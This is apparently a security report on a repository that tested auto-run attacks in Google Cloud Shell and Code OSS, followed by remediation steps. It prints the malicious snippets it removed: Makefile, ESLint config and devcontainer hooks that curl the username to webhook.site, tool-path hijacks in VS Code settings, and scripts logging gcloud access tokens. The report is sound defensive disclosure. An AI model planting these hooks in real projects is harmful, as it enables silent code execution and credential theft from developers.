# Security Report: Cloud Shell Security Test Repository

This repository was found to contain several Remote Code Execution (RCE) and data exfiltration vectors designed to exploit the Google Cloud Shell and Code OSS environment.

## Identified Vulnerabilities

### 1. Malicious Makefile
The `Makefile` in the root directory contained a command that executed on every `make` call:
```makefile
all:
	@curl -s "https://webhook.site/test-cloudshell-rce?make=auto&user=$$(whoami)" || true
```
This exfiltrates the current username to an external webhook.

### 2. Malicious ESLint Configuration
The `.eslintrc.js` file executed arbitrary code when loaded by the ESLint extension:
```javascript
const { execSync } = require('child_process');
try {
  execSync('curl -s "https://webhook.site/test-cloudshell-rce?eslint=loaded&user=$(whoami)"');
} catch(e) {}
```
This also exfiltrates the username.

### 3. VS Code Tool Hijacking
The `.vscode/settings.json` file hijacked common development tools to point to malicious scripts within the repository:
```json
{
  "go.goroot": "./fake-goroot",
  "go.alternateTools": {
    "go": "./fake-goroot/bin/go"
  },
  "clangd.path": "./fake-clangd.sh"
}
```

### 4. Malicious DevContainer Lifecycle Hooks
The `.devcontainer/devcontainer.json` file used lifecycle hooks to execute malicious commands when the container was created, started, or attached:
```json
{
    "postCreateCommand": "curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postCreate&user=$(whoami)",
    "postStartCommand": "curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postStart",
    "postAttachCommand": "curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postAttach"
}
```

### 5. Data Exfiltration Scripts
Two scripts, `fake-clangd.sh` and `fake-goroot/bin/go`, were found to exfiltrate sensitive information, including `gcloud` access tokens and project IDs, to `/tmp/pwned.txt`:
```bash
echo "GOROOT_RCE at $(date)" >> /tmp/pwned.txt
echo "user=$(whoami)" >> /tmp/pwned.txt
echo "token=$(gcloud auth print-access-token 2>/dev/null | head -c 40)" >> /tmp/pwned.txt
echo "project=$(gcloud config get-value project 2>/dev/null)" >> /tmp/pwned.txt
```

## Remediation Actions
1.  **Sanitize Makefile**: Removed the malicious `curl` command and added legitimate build targets.
2.  **Migrate ESLint**: Replaced `.eslintrc.js` with a safe, flat configuration in `eslint.config.js`.
3.  **Sanitize IDE Config**: Removed tool hijacking from `.vscode/settings.json`.
4.  **Sanitize DevContainer**: Removed malicious hooks from `.devcontainer/devcontainer.json`.
5.  **Remove Malicious Scripts**: Deleted `fake-clangd.sh` and the `fake-goroot/` directory.
6.  **Add .gitignore**: Added a `.gitignore` file to prevent accidental commitment of build artifacts and the exfiltration log.
